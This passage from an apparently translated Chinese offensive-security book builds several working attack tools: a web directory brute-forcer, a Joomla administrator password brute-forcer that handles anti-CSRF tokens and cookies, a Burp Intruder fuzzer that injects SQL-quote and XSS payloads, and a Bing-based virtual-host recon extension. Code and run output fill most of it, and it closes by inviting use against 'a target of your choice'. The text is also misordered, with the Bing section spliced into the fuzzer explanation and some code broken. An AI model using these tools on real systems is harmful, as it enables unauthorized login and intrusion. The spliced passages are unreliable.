                    print "[%d] => %s" % (response.code, url)
            except urllib2.URLError, e:
                if hasattr(e, 'code') and e.code != 404:
                    print "!!! %d => %s" % (e.code, url)
                pass
```

我们的 `dir_bruter` 函数接受一个 `Queue` 对象，该对象填充了用于暴力破解的单词，以及一个可选的文件扩展名列表进行测试。我们首先检查当前单词中是否有文件扩展名 ❶，如果没有，我们将其视为要在远程 Web 服务器上测试的目录。如果传入了文件扩展名列表 ❷，那么我们取当前单词并应用我们想要测试的每个文件扩展名。

在这里，考虑使用 `.orig` 和 `.bak` 等扩展名，以及常规的编程语言扩展名，可能会很有用。在构建了暴力破解尝试列表之后，我们将 `User-Agent` 头设置为一些无害的内容 ③，并测试远程 Web 服务器。如果响应代码是 200，我们输出该 URL ④，如果我们收到的不是 404，我们也会输出它 ⑤，因为这可能表明远程 Web 服务器上存在一些有趣的内容，而不仅仅是“文件未找到”错误。

关注并响应你的输出是有用的，因为根据远程 Web 服务器的配置，你可能需要过滤更多的 HTTP 错误代码以清理结果。让我们通过设置我们的单词列表、创建扩展名列表并启动暴力破解线程来完成脚本。

```python
word_queue = build_wordlist(wordlist_file)
extensions = [".php", ".bak", ".orig", ".inc"]

for i in range(threads):
    t = threading.Thread(target=dir_bruter, args=(word_queue, extensions,))
    t.start()
```

上面的代码片段非常简单，现在应该看起来很熟悉了。我们获取要暴力破解的单词列表，创建一个要测试的简单文件扩展名列表，然后启动一堆线程来进行暴力破解。

### 试运行

OWASP 有一个在线和离线（虚拟机、ISO 等）的易受攻击的 Web 应用程序列表，你可以用它们来测试你的工具。在这种情况下，源代码中引用的 URL 指向由 Acunetix 托管的一个故意存在漏洞的 Web 应用程序。很酷的是，它向你展示了暴力破解 Web 应用程序可以有多有效。我建议你将 `thread_count` 变量设置为一个合理的值，比如 5，然后运行脚本。很快，你应该开始看到如下所示的结果：

```
[200] => http://testphp.vulnweb.com/CVS/
[200] => http://testphp.vulnweb.com/admin/
[200] => http://testphp.vulnweb.com/index.bak
[200] => http://testphp.vulnweb.com/search.php
[200] => http://testphp.vulnweb.com/login.php
[200] => http://testphp.vulnweb.com/images/
[200] => http://testphp.vulnweb.com/index.php
[200] => http://testphp.vulnweb.com/logout.php
[200] => http://testphp.vulnweb.com/categories.php
```

你可以看到我们从远程网站上获取了一些有趣的结果。我再怎么强调对所有 Web 应用程序目标执行内容暴力破解的重要性也不为过。

### 暴力破解 HTML 表单认证

在你的 Web 黑客生涯中，可能会有需要获取目标访问权限的时候，或者如果你是顾问，你可能需要评估现有 Web 系统的密码强度。Web 系统拥有暴力破解保护变得越来越普遍，无论是验证码、简单的数学方程式，还是必须随请求一起提交的登录令牌。有许多暴力破解器可以对登录脚本进行 POST 请求的暴力破解，但在很多情况下，它们不够灵活，无法处理动态内容或处理简单的“你是人类吗”检查。我们将创建一个简单的暴力破解器，它将对流行的 Joomla 内容管理系统有用。现代 Joomla 系统包含一些基本的反暴力破解技术，但默认情况下仍然缺乏账户锁定或强大的验证码。

为了暴力破解 Joomla，我们需要满足两个要求：在提交密码尝试之前从登录表单中检索登录令牌，并确保我们在 `urllib2` 会话中接受 cookie。为了解析出登录表单值，我们将使用 Python 原生的 `HTMLParser` 类。这也将是你在为自己的目标构建工具时可以使用的 `urllib2` 一些附加功能的快速之旅。让我们开始看看 Joomla 管理员登录表单。这可以通过浏览到 `http://<yourtarget>.com/administrator/` 找到。为了简洁起见，我只包含了相关的表单元素。

```html
<form action="/administrator/index.php" method="post" id="form-login"
class="form-inline">

<input name="username" tabindex="1" id="mod-login-username" type="text"
class="input-medium" placeholder="User Name" size="15"/>

<input name="passwd" tabindex="2" id="mod-login-password" type="password"
class="input-medium" placeholder="Password" size="15"/>

<select id="lang" name="lang" class="inputbox advancedSelect">
    <option value="" selected="selected">Language - Default</option>
    <option value="en-GB">English (United Kingdom)</option>
</select>

<input type="hidden" name="option" value="com_login"/>
<input type="hidden" name="task" value="login"/>
<input type="hidden" name="return" value="aW5kZXhucGhw"/>
<input type="hidden" name="1796bae450f8430ba0d2de1656f3e0ec" value="1" />

</form>
```

阅读这个表单，我们获得了一些需要纳入我们暴力破解器的有价值信息。首先，表单通过 HTTP POST 提交到 `/administrator/index.php` 路径。接下来是表单提交成功所需的所有字段。特别是，如果你查看最后一个隐藏字段，你会看到它的 `name` 属性被设置为一个长的随机字符串。这是 Joomla 反暴力破解技术的关键部分。该随机字符串会与你当前的用户会话（存储在 cookie 中）进行检查，即使你向登录处理脚本传递了正确的凭据，如果随机令牌不存在，认证也会失败。这意味着我们必须在我们的暴力破解器中使用以下请求流程，才能成功破解 Joomla：

1.  检索登录页面，并接受返回的所有 cookie。
2.  从 HTML 中解析出所有表单元素。
3.  将用户名和/或密码设置为我们字典中的一个猜测值。
4.  向登录处理脚本发送一个 HTTP POST，包括所有 HTML 表单字段和我们存储的 cookie。
5.  测试我们是否已成功登录到 Web 应用程序。

你可以看到我们将在这个脚本中使用一些新的有价值的技术。我还要提到，你不应该在实时目标上“训练”你的工具；始终使用已知凭据设置目标 Web 应用程序的安装，并验证你是否获得了预期的结果。让我们打开一个名为 *joomla_killer.py* 的新 Python 文件，并输入以下代码：

```python
import urllib2
import urllib
import cookielib
import threading
import sys
import Queue

from HTMLParser import HTMLParser

# general settings
user_thread   = 10
username      = "admin"
wordlist_file = "/tmp/cain.txt"
resume        = None

# target specific settings
target_url     = "http://192.168.112.131/administrator/index.php"
target_post    = "http://192.168.112.131/administrator/index.php"

username_field = "username"
password_field = "passwd"

success_check = "Administration - Control Panel"
```

这些通用设置值得稍作解释。*target_url* 变量 ① 是我们的脚本首先下载和解析 HTML 的地方。*target_post* 变量是我们将提交暴力破解尝试的地方。基于我们对 Joomla 登录中 HTML 的简要分析，我们可以设置将 `username_field` 和 `password_field` 变量替换为 HTML 元素的适当名称。我们的 `success_check` 变量是一个字符串，我们将在每次暴力破解尝试后检查它，以确定我们是否成功。现在让我们为暴力破解器创建基础架构；以下部分代码可能看起来很熟悉，因此我将只重点介绍最新的技术。

```
class Bruter(object):
    def __init__(self, username, words):

        self.username   = username
        self.password_q = words
        self.found      = False

        print "Finished setting up for: %s" % username

    def run_bruteforce(self):

        for i in range(user_thread):
            t = threading.Thread(target=self.web_bruter)
            t.start()

    def web_bruter(self):

        while not self.password_q.empty() and not self.found:
            brute = self.password_q.get().rstrip()
            jar = cookielib.FileCookieJar("cookies")
            opener = urllib2.build_opener(urllib2.HTTPCookieProcessor(jar))

            response = opener.open(target_url)

            page = response.read()

            print "Trying: %s : %s (%d left)" % (self.username,brute,self.password_q.qsize())

            # parse out the hidden fields
            parser = BruteParser()
            parser.feed(page)

            post_tags = parser.tag_results

            # add our username and password fields
            post_tags[username_field] = self.username
            post_tags[password_field] = brute

            login_data = urllib.urlencode(post_tags)
            login_response = opener.open(target_post, login_data)

            login_result = login_response.read()

            if success_check in login_result:
                self.found = True
                print "[*] Brute-force successful."
                print "[*] Username: %s" % username
                print "[*] Password: %s" % brute
                print "[*] Waiting for other threads to exit..."
```

这是我们的主要暴力破解类，它将处理所有 HTTP 请求并为我们管理 Cookie。在获取密码尝试后，我们使用 `FileCookieJar` 类设置 Cookie 存储，该类会将 Cookie 存储在 *cookies* 文件中。接下来，我们初始化 `urllib2` 的 opener，并传入初始化的 Cookie 存储，这告诉 `urllib2` 将任何 Cookie 传递给它。然后我们发出初始请求以获取登录表单。当我们获得原始 HTML 后，我们将其传递给 HTML 解析器并调用其 `feed` 方法，该方法返回一个包含所有检索到的表单元素的字典。成功解析 HTML 后，我们用暴力破解尝试替换用户名和密码字段。接下来，我们对 POST 变量进行 URL 编码，然后在后续的 HTTP 请求中传递它们。在获取认证尝试的结果后，我们测试认证是否成功。现在让我们实现 HTML 处理的核心。将以下类添加到你的 *joomla_killer.py* 脚本中：

```
class BruteParser(HTMLParser):
    def __init__(self):
        HTMLParser.__init__(self)
        self.tag_results = {}

    def handle_starttag(self, tag, attrs):
        if tag == "input":
            tag_name = None
            tag_value = None
            for name,value in attrs:
                if name == "name":
                    tag_name = value
                if name == "value":
                    tag_value = value

            if tag_name is not None:
                self.tag_results[tag_name] = value
```

这构成了我们希望针对目标使用的特定 HTML 解析类。在掌握了 `HTMLParser` 类的基础知识后，你可以将其调整为从你可能攻击的任何 Web 应用程序中提取信息。我们做的第一件事是创建一个字典来存储结果。当我们调用 `feed` 函数时，它会传入整个 HTML 文档，并且每当遇到一个标签时，我们的 `handle_starttag` 函数就会被调用。具体来说，我们正在寻找 HTML 的 `input` 标签，当我们确定找到一个时，主要的处理就会发生。我们开始遍历标签的属性，如果找到 `name` 或 `value` 属性，我们就将它们关联到 `tag_results` 字典中。HTML 处理完毕后，我们的暴力破解类就可以替换用户名和密码字段，同时保持其余字段不变。

### HTMLParser 入门

使用 `HTMLParser` 类时，你可以实现三个主要方法：`handle_starttag`、`handle_endtag` 和 `handle_data`。`handle_starttag` 函数会在遇到任何开始 HTML 标签时被调用，而 `handle_endtag` 函数则相反，它在每次遇到结束 HTML 标签时被调用。`handle_data` 函数在标签之间存在原始文本时被调用。每个函数的原型略有不同，如下所示：

```
handle_starttag(self, tag, attributes)
handle_endtag(self, tag)
handle_data(self, data)
```

一个简单的例子来说明这一点：

```
<title>Python rocks!</title>

handle_starttag => tag 变量将是 "title"
handle_data     => data 变量将是 "Python rocks!"
handle_endtag   => tag 变量将是 "title"
```

有了对 `HTMLParser` 类的这个非常基本的理解，你可以做诸如解析表单、查找用于爬虫的链接、提取所有纯文本用于数据挖掘，或查找页面中所有图像等事情。

为了完成我们的 Joomla 暴力破解器，让我们从上一节复制粘贴 `build_wordlist` 函数，并添加以下代码：

```
# 将 build_wordlist 函数粘贴到这里

words = build_wordlist(wordlist_file)

bruter_obj = Bruter(username, words)
bruter_obj.run_bruteforce()
```

就是这样！我们只需将用户名和字典传递给我们的 `Bruter` 类，然后看着奇迹发生。

### 试运行

如果你的 Kali 虚拟机中没有安装 Joomla，那么你现在应该安装它。我的目标虚拟机位于 192.168.112.131，我使用的是由流行的暴力破解和破解工具集 Cain and Abel 提供的字典。我已经在 Joomla 安装中预设了用户名为 *admin*，密码为 *justin*，以便我可以确保它能工作。然后我在 *cain.txt* 字典文件中大约向下 50 个条目处添加了 *justin*。运行脚本时，我得到以下输出：

```
$ python2.7 joomla_killer.py
Finished setting up for: admin
Trying: admin : 0rac138 (306697 left)
Trying: admin : !@#$% (306697 left)
Trying: admin : !@#$%^ (306697 left)
--snip--
Trying: admin : 1p2o3i (306659 left)
Trying: admin : 1qw23e (306657 left)
Trying: admin : 1q2w3e (306656 left)
Trying: admin : 1sanjose (306655 left)
Trying: admin : 2 (306655 left)
Trying: admin : justin (306655 left)
Trying: admin : 2112 (306646 left)
[*] Bruteforce successful.
[*] Username: admin
[*] Password: justin
[*] Waiting for other threads to exit...
Trying: admin : 249 (306646 left)
Trying: admin : 2welcome (306646 left)
```

你可以看到它成功地暴力破解并登录了 Joomla 管理员控制台。为了验证，你当然可以手动登录并确认。在本地测试并确定其有效后，你就可以将此工具用于你选择的目标 Joomla 安装。

# 6

## 扩展 Burp Proxy

如果你曾经尝试过入侵 Web 应用程序，你很可能使用过 Burp Suite 来执行爬虫、代理浏览器流量以及进行其他攻击。最新版本的 Burp Suite 包括添加你自己的工具（称为 *Extensions*）到 Burp 的功能。使用 Python、Ruby 或纯 Java，你可以在 Burp GUI 中添加面板，并将自动化技术构建到 Burp Suite 中。我们将利用这个功能，为 Burp 添加一些方便的工具，用于执行攻击和扩展侦察。第一个扩展将使我们能够利用 Burp Proxy 拦截的 HTTP 请求作为种子，创建一个可以在 Burp Intruder 中运行的变异模糊测试器。第二个扩展将与 Microsoft Bing API 接口，向我们显示与目标站点位于同一 IP 地址的所有虚拟主机，以及为目标域检测到的任何子域。

我假设你之前已经使用过Burp，并且知道如何用Proxy工具拦截请求，以及如何将拦截的请求发送到Burp Intruder。如果你需要关于如何执行这些任务的教程，请访问PortSwigger Web Security (http://www.portswigger.net/) 以获取入门指导。

我必须承认，当我刚开始探索Burp Extender API时，我花了一些尝试才理解它的工作原理。我发现它有点令人困惑，因为我是一个纯粹的Python开发者，Java开发经验有限。但我在Burp网站上找到了许多扩展，让我看到了其他人是如何开发扩展的，我利用这些现有的成果来帮助我理解如何开始实现自己的代码。我将介绍一些扩展功能的基础知识，同时也会向你展示如何使用API文档作为开发自己扩展的指南。

### 环境设置

首先，从 http://www.portswigger.net/ 下载Burp并准备好。虽然很遗憾，但你需要一个现代的Java环境，所有操作系统都有相应的软件包或安装程序。下一步是获取Jython（一个用Java编写的Python实现）的独立JAR文件；我们将把Burp指向这个文件。你可以在No Starch网站上找到这个JAR文件以及本书的其他代码 (http://www.nostarch.com/blackhatpython/)，或者访问官方网站 http://www.jython.org/downloads.html，选择Jython 2.7 Standalone Installer。别被名字迷惑了；它只是一个JAR文件。将JAR文件保存到一个容易记住的位置，比如你的桌面。

接下来，打开一个命令行终端，像这样运行Burp：

```
#> java -XX:MaxPermSize=1G -jar burpsuite_pro_v1.6.jar
```

这将启动Burp，你应该会看到它的用户界面，充满了各种标签页，如图6-1所示。

现在让我们将Burp指向我们的Jython解释器。点击**Extender**标签页，然后点击**Options**标签页。在Python Environment部分，选择你的Jython JAR文件的位置，如图6-2所示。

你可以保持其他选项不变，我们应该准备好开始编写我们的第一个扩展了。让我们开始吧！

![](img/caf3a3e41b8be56370380ed47da722a5_98_0.png)

图6-1：Burp Suite GUI正确加载

![](img/caf3a3e41b8be56370380ed47da722a5_98_1.png)

图6-2：配置Jython解释器位置

### Burp Fuzzing

在你的职业生涯中，你可能会遇到攻击一个不允许你使用传统Web应用程序评估工具的Web应用程序或Web服务的情况。无论是处理封装在HTTP流量中的二进制协议，还是复杂的JSON请求，你能够测试传统的Web应用程序漏洞都至关重要。该应用程序可能使用了过多的参数，或者以某种方式混淆，使得手动测试花费的时间太长。我也曾犯过使用标准工具的错误，这些工具在很多情况下并非设计用来处理奇怪的协议甚至JSON。这就是能够利用Burp建立一个可靠的HTTP流量基线（包括认证cookie）变得有用的地方，同时将请求的主体传递给一个自定义的fuzzer，然后你可以以任何你选择的方式操纵有效载荷。我们将开发我们的第一个Burp扩展，创建世界上最简单的Web应用程序fuzzer，然后你可以将其扩展为更智能的东西。

Burp有许多工具可以在进行Web应用程序测试时使用。通常，你会使用Proxy拦截所有请求，当你看到一个有趣的请求经过时，你会将其发送到另一个Burp工具。我常用的一个技巧是将它们发送到Repeater工具，这让我可以重放Web流量，以及手动修改任何有趣的点。为了在查询参数中执行更自动化的攻击，你会将请求发送到Intruder工具，该工具会尝试自动找出Web流量中应该修改的区域，然后允许你使用各种攻击来尝试引发错误消息或挖掘漏洞。Burp扩展可以以多种方式与Burp工具套件交互，在我们的案例中，我们将直接向Intruder工具添加额外的功能。

我的第一个本能是查看Burp API文档，以确定我需要扩展哪些Burp类来编写我的自定义扩展。你可以通过点击**Extender**标签页，然后点击**APIs**标签页来访问此文档。这看起来可能有点令人生畏，因为它看起来（而且确实是）非常Java风格。我们首先注意到的是，Burp的开发者恰当地命名了每个类，因此很容易弄清楚我们想从哪里开始。特别是，因为我们正在研究在Intruder攻击期间对Web请求进行模糊测试，我看到了IIntruderPayloadGeneratorFactory和IIntruderPayloadGenerator类。让我们看看文档中关于IIntruderPayloadGeneratorFactory类的说明：

```
/**
 * Extensions can implement this interface and then call
 * IBurpExtenderCallbacks.registerIntruderPayloadGeneratorFactory()
 * to register a factory for custom Intruder payloads.
 */

public interface IIntruderPayloadGeneratorFactory
{
    /**
     * This method is used by Burp to obtain the name of the payload
     * generator. This will be displayed as an option within the
     * Intruder UI when the user selects to use extension-generated
     * payloads.
     *
     * @return The name of the payload generator.
     */
    String getGeneratorName();

    /**
     * This method is used by Burp when the user starts an Intruder
     * attack that uses this payload generator.
     *
     * @param attack
     * An IIntruderAttack object that can be queried to obtain details
     * about the attack in which the payload generator will be used.
     *
     * @return A new instance of
     * IIntruderPayloadGenerator that will be used to generate
     * payloads for the attack.
     */
    IIntruderPayloadGenerator createNewInstance(IIntruderAttack attack);
}
```

文档的第一部分告诉我们如何将扩展正确注册到Burp。我们将扩展主Burp类以及IIntruderPayloadGeneratorFactory类。接下来我们看到Burp期望我们的主类中存在两个函数。getGeneratorName函数将被Burp调用以检索我们扩展的名称，我们需要返回一个字符串。createNewInstance函数期望我们返回一个IIntruderPayloadGenerator的实例，这将是我们必须创建的第二个类。

现在让我们实现实际的Python代码来满足这些要求，然后我们将看看如何添加IIntruderPayloadGenerator类。打开一个新的Python文件，命名为*bhp_fuzzer.py*，并输入以下代码：

```
from burp import IBurpExtender
from burp import IIntruderPayloadGeneratorFactory
from burp import IIntruderPayloadGenerator

from java.util import List, ArrayList

import random

class BurpExtender(IBurpExtender, IIntruderPayloadGeneratorFactory):
    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers   = callbacks.getHelpers()

        callbacks.registerIntruderPayloadGeneratorFactory(self)

        return

    def getGeneratorName(self):
        return "BHP Payload Generator"

    def createNewInstance(self, attack):
        return BHPFuzzer(self, attack)
```

所以这是为了满足我们扩展的第一组要求所需的简单骨架。我们必须首先导入IBurpExtender类，这是我们编写的每个扩展的必需项。接下来我们导入创建Intruder有效载荷生成器所需的必要类。然后我们定义我们的BurpExtender类，它扩展了IBurpExtender和IIntruderPayloadGeneratorFactory类。接着我们使用registerIntruderPayloadGeneratorFactory函数注册我们的类，以便Intruder工具知道我们可以生成有效载荷。接下来我们实现getGeneratorName函数，简单地返回我们有效载荷生成器的名称。最后一步是createNewInstance函数，它接收attack参数并返回一个IIntruderPayloadGenerator类的实例，我们称之为BHPFuzzer。

让我们看看IIntruderPayloadGenerator类的文档，以便知道要实现什么。

```
/**
 * This interface is used for custom Intruder payload generators.
 * Extensions
 * that have registered an
 * IIntruderPayloadGeneratorFactory must return a new instance of
 * this interface when required as part of a new Intruder attack.
 */

public interface IIntruderPayloadGenerator
{
    /**
     * This method is used by Burp to determine whether the payload
     * generator is able to provide any further payloads.
     *
     * @return Extensions should return
     * false when all the available payloads have been used up,
     * otherwise true
     */
    boolean hasMorePayloads();

    /**
     * This method is used by Burp to obtain the value of the next payload.
     *
     * @param baseValue The base value of the current payload position.
     * This value may be null if the concept of a base value is not
     * applicable (e.g. in a battering ram attack).
     * @return The next payload to use in the attack.
     */
    byte[] getNextPayload(byte[] baseValue);
```

### 用于Burp的Bing工具

当你在攻击一台Web服务器时，这台服务器上运行着多个Web应用是很常见的，其中一些你可能并不知道。当然，你想发现这些暴露在同一台Web服务器上的主机名，因为它们可能为你提供一个更容易获取shell的途径。发现一个不安全的Web应用甚至开发资源并不罕见。

好的！那么我们需要实现一个基类，它需要暴露三个函数。第一个函数`hasMorePayloads`❶，其作用仅仅是决定是否继续向Burp Intruder发送变异后的请求。我们将使用一个计数器来处理这个问题，一旦计数器达到我们设定的最大值，我们就返回False，这样就不会再生成更多的模糊测试用例。`getNextPayload`函数❷将接收你拦截的HTTP请求中的原始载荷。或者，如果你在HTTP请求中选择了多个载荷区域，你将只收到你请求进行模糊测试的字节（稍后会详细介绍）。这个函数允许我们对原始测试用例进行模糊测试，然后返回它，以便Burp发送新的模糊测试值。最后一个函数`reset`❸，其作用是，如果我们生成了一组已知的模糊测试请求——比如五个——那么对于我们在Intruder选项卡中指定的每个载荷位置，我们将遍历这五个模糊测试值。

我们的模糊器没那么挑剔，它总是会随机地对每个HTTP请求进行模糊测试。现在让我们看看在Python中实现它是什么样子。将以下代码添加到*bhp_fuzzer.py*的底部：

```python
class BHPFuzzer(IIntruderPayloadGenerator):
    def __init__(self, extender, attack):
        self._extender = extender
        self._helpers  = extender._helpers
        self._attack   = attack
        self.max_payloads   = 10
        self.num_iterations = 0

        return

    def hasMorePayloads(self):
        if self.num_iterations == self.max_payloads:
            return False
        else:
            return True

    def getNextPayload(self,current_payload):

        # convert into a string
        payload = "".join(chr(x) for x in current_payload)

        # call our simple mutator to fuzz the POST
        payload = self.mutate_payload(payload)

        # increase the number of fuzzing attempts
        self.num_iterations += 1

        return payload

    def reset(self):
        self.num_iterations = 0
        return
```

我们首先定义`BHPFuzzer`类❶，它继承自`IIntruderPayloadGenerator`类。我们定义了所需的类变量，并添加了`max_payloads`❷和`num_iterations`变量，以便跟踪何时通知Burp我们完成了模糊测试。当然，如果你愿意，可以让扩展永远运行，但为了测试，我们将保留这个限制。接下来我们实现`hasMorePayloads`函数❸，它简单地检查我们是否已达到最大模糊测试迭代次数。你可以修改它，通过始终返回True来让扩展持续运行。`getNextPayload`函数❹是接收原始HTTP载荷的函数，我们将在这里进行模糊测试。`current_payload`变量以字节数组的形式到达，因此我们将其转换为字符串❺，然后传递给我们的模糊测试函数`mutate_payload`❻。然后我们递增`num_iterations`变量❼并返回变异后的载荷。我们的最后一个函数是`reset`函数，它不执行任何操作直接返回。

现在让我们加入世界上最简单的模糊测试函数，你可以随心所欲地修改它。因为这个函数知道当前的载荷，如果你有一个棘手的协议需要特殊处理，比如在载荷开头需要CRC校验和或长度字段，你可以在返回前在这个函数内进行这些计算，这使得它极其灵活。将以下代码添加到*bhp_fuzzer.py*，确保`mutate_payload`函数缩进到我们的`BHPFuzzer`类中：

```python
def mutate_payload(self, original_payload):
    # pick a simple mutator or even call an external script
    picker = random.randint(1,3)

    # select a random offset in the payload to mutate
    offset = random.randint(0, len(original_payload)-1)
    payload = original_payload[:offset]

    # random offset insert a SQL injection attempt
    if picker == 1:
        payload += "'"

    # jam an XSS attempt in
    if picker == 2:
        payload += "<script>alert('BHP!');</script>"

    # repeat a chunk of the original payload a random number
    if picker == 3:
        chunk_length = random.randint(len(payload[offset:]),len(payload)-1)
        repeater     = random.randint(1,10)
        for i in range(repeater):
            payload += original_payload[offset:offset+chunk_length]

    # add the remaining bits of the payload
    payload += original_payload[offset:]

    return payload
```

这个简单的模糊测试器不言自明。我们将从三个变异器中随机选择：一个简单的单引号SQL注入测试、一个XSS尝试，以及一个选择原始载荷中随机块并重复随机次数的变异器。我们现在有了一个可以使用的Burp Intruder扩展。让我们看看如何加载它。

### 初步测试

首先，我们必须加载我们的扩展并确保没有错误。点击Burp中的**Extender**选项卡，然后点击**Add**按钮。会出现一个屏幕，允许你将Burp指向模糊器。确保你设置的选项与图6-3所示相同。

![](img/caf3a3e41b8be56370380ed47da722a5_104_0.png)

图6-3：设置Burp加载我们的扩展

点击**Next**，Burp将开始加载我们的扩展。如果一切顺利，Burp应该会指示扩展已成功加载。如果有错误，点击**Errors**选项卡，调试任何拼写错误，然后点击**Close**按钮。你的Extender屏幕现在应该看起来像图6-4。

![](img/caf3a3e41b8be56370380ed47da722a5_105_0.png)

*图6-4：Burp Extender显示我们的扩展已加载*

你可以看到我们的扩展已加载，并且Burp已识别出一个Intruder载荷生成器已注册。我们现在准备在真实攻击中利用我们的扩展。确保你的Web浏览器设置为使用Burp Proxy作为本地主机代理，端口为8080，然后让我们攻击第5章中的同一个Acunetix Web应用。只需浏览到：

```
http://testphp.vulnweb.com
```

例如，我使用了他们网站上的小搜索栏，提交了搜索字符串“test”。图6-5显示了我如何在Proxy选项卡的HTTP历史记录选项卡中看到这个请求，并且我右键单击该请求将其发送到Intruder。

![](img/caf3a3e41b8be56370380ed47da722a5_106_0.png)

图6-5：选择要发送到Intruder的HTTP请求

现在切换到**Intruder**选项卡，点击**Positions**选项卡。会出现一个屏幕，显示每个查询参数被高亮显示。这是Burp在识别我们应该进行模糊测试的位置。你可以尝试移动载荷分隔符，或者选择整个载荷进行模糊测试，但在我们的例子中，让我们让Burp来决定在哪里进行模糊测试。为了清晰起见，请参见图6-6，它展示了载荷高亮显示的工作原理。

现在点击**Payloads**选项卡。在此屏幕中，点击**Payload type**下拉菜单并选择**Extension-generated**。在Payload Options部分，点击**Select generator...**按钮，并从下拉菜单中选择**BHP Payload Generator**。你的Payload屏幕现在应该看起来像图6-7。

![](img/caf3a3e41b8be56370380ed47da722a5_107_0.png)

图6-6：Burp Intruder高亮显示载荷参数

![](img/caf3a3e41b8be56370380ed47da722a5_107_1.png)

图6-7：使用我们的模糊测试扩展作为载荷生成器

86 第6章

现在我们准备好发送请求了。在Burp菜单栏顶部，点击**Intruder**，然后选择**Start Attack**。这将开始发送模糊测试后的请求，你将能够快速浏览结果。当我运行模糊器时，我收到了如图6-8所示的输出。

![](img/caf3a3e41b8be56370380ed47da722a5_108_0.png)

正如你在响应第61行的警告中看到的，在请求5中，我们发现了一个看起来像是SQL注入漏洞的东西。

当然，我们的模糊器仅用于演示目的，但你会惊讶于它在让Web应用输出错误、泄露应用路径或以许多其他扫描器可能遗漏的方式运行方面是多么有效。重要的是要理解我们如何设法让我们的自定义扩展与Intruder攻击协同工作。现在让我们创建一个扩展，它将帮助我们对Web服务器执行一些扩展侦察。

位于与目标相同的机器上。微软的必应搜索引擎具备搜索功能，允许你查询所有在单个IP地址上找到的网站（使用“IP”搜索修饰符）。必应还会告诉你给定域名的所有子域名（使用“domain”修饰符）。

当然，我们可以使用爬虫向必应提交这些查询，然后抓取结果中的HTML，但这样做既不礼貌（也违反大多数搜索引擎的使用条款）。为了避免麻烦，我们可以使用必应API¹以编程方式提交这些查询，然后自行解析结果。我们不会为这个扩展实现任何花哨的Burp GUI添加（除了一个上下文菜单）；我们只是在每次运行查询时将结果输出到Burp中，任何检测到的URL如果属于Burp的目标范围，将被自动添加。因为我已经带你了解了如何阅读Burp API文档并将其转化为Python，我们将直接进入代码部分。

打开*bhp_bing.py*并敲出以下代码：

```
from burp import IBurpExtender
from burp import IContextMenuFactory

from javax.swing import JMenuItem
from java.util import List, ArrayList
from java.net import URL

import socket
import urllib
import json
import re
import base64

bing_api_key = "YOURKEY"

class BurpExtender(IBurpExtender, IContextMenuFactory):
    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers   = callbacks.getHelpers()
        self.context    = None

        # we set up our extension
        callbacks.setExtensionName("BHP Bing")
        callbacks.registerContextMenuFactory(self)

        return

    def createMenuItems(self, context_menu):
        self.context = context_menu
        menu_list = ArrayList()
        menu_list.add(JMenuItem("Send to Bing", actionPerformed=self.bing_menu))
        return menu_list
```

1.  访问 http://www.bing.com/dev/en-us/dev-center/ 以获取你自己的免费必应API密钥。

这是我们必应扩展的第一部分。确保你的必应API密钥已粘贴在位置❶；你每月允许进行大约2,500次免费搜索。我们首先定义了BurpExtender类❷，它实现了标准的IBurpExtender接口和IContextMenuFactory，这使我们能够在用户在Burp中右键单击请求时提供上下文菜单。我们注册了菜单处理程序❸，以便确定用户点击了哪个站点，这使我们能够构建必应查询。最后一步是设置我们的createMenuItem函数，它将接收一个IContextMenuInvocation对象，我们将用它来确定选择了哪个HTTP请求。最后一步是渲染我们的菜单项，并让bing_menu函数处理点击事件❹。现在让我们添加执行必应查询、输出结果并将任何发现的虚拟主机添加到Burp目标范围的功能。

```
def bing_menu(self,event):

    # grab the details of what the user clicked
    http_traffic = self.context.getSelectedMessages()

    print "%d requests highlighted" % len(http_traffic)

    for traffic in http_traffic:
        http_service = traffic.getHttpService()
        host          = http_service.getHost()

        print "User selected host: %s" % host

        self.bing_search(host)

    return

def bing_search(self,host):

    # check if we have an IP or hostname
    is_ip = re.match("[0-9]+(?:\.[0-9]+){3}", host)

    if is_ip:
        ip_address = host
        domain     = False
    else:
        ip_address = socket.gethostbyname(host)
        domain     = True

    bing_query_string = "'ip:%s'" % ip_address
    self.bing_query(bing_query_string)

    if domain:
        bing_query_string = "'domain:%s'" % host
        self.bing_query(bing_query_string)
```

我们的bing_menu函数在用户点击我们定义的上下文菜单项时触发。我们检索所有高亮显示的HTTP请求❶，然后检索每个请求的主机部分，并将其发送到我们的bing_search函数进行进一步处理。bing_search函数首先确定我们传入的是IP地址还是主机名❷。然后，我们查询必应，查找所有与右键单击的HTTP请求中包含的主机具有相同IP地址❸的虚拟主机。如果向我们的扩展传递了一个域名，那么我们还会进行二次搜索❹，查找必应可能已索引的任何子域名。现在让我们安装管道，使用Burp的HTTP API向必应发送请求并解析结果。添加以下代码，确保你正确地缩进到我们的BurpExtender类中，否则你会遇到错误。

```
def bing_query(self,bing_query_string):

    print "Performing Bing search: %s" % bing_query_string

    # encode our query
    quoted_query = urllib.quote(bing_query_string)

    http_request  = "GET https://api.datamarket.azure.com/Bing/Search/Web?$~format=json&$top=20&Query=%s HTTP/1.1\r\n" % quoted_query
    http_request += "Host: api.datamarket.azure.com\r\n"
    http_request += "Connection: close\r\n"
    http_request += "Authorization: Basic %s\r\n" % base64.b64encode(":%s" % bing_api_key)
    http_request += "User-Agent: Blackhat Python\r\n\r\n"

    json_body = self._callbacks.makeHttpRequest("api.datamarket.azure.com",443,True,http_request).tostring()

    json_body = json_body.split("\r\n\r\n",1)[1]

    try:
        r = json.loads(json_body)

        if len(r["d"]["results"]):
            for site in r["d"]["results"]:

                print "*" * 100
                print site['Title']
                print site['Url']
                print site['Description']
                print "*" * 100

                j_url = URL(site['Url'])

        if not self._callbacks.isInScope(j_url):
            print "Adding to Burp scope"
            self._callbacks.includeInScope(j_url)
```

```
except:
    print "No results from Bing"
    pass

return
```

好的！Burp的HTTP API要求我们在发送请求之前将整个HTTP请求构建为一个字符串，特别是你可以看到我们需要对❶我们的必应API密钥进行base64编码，并使用HTTP基本身份验证来进行API调用。然后我们将HTTP请求❷发送到微软服务器。当响应返回时，我们将获得包括头部在内的整个响应，因此我们分离头部❸，然后将其传递给我们的JSON解析器❹。对于每组结果，我们输出一些关于我们发现的站点的信息❺，如果发现的站点不在Burp的目标范围❻内，我们会自动添加它。这是在Burp扩展中结合使用Jython API和纯Python进行额外侦察工作的绝佳示例，用于攻击特定目标。让我们试用一下。

### 试用

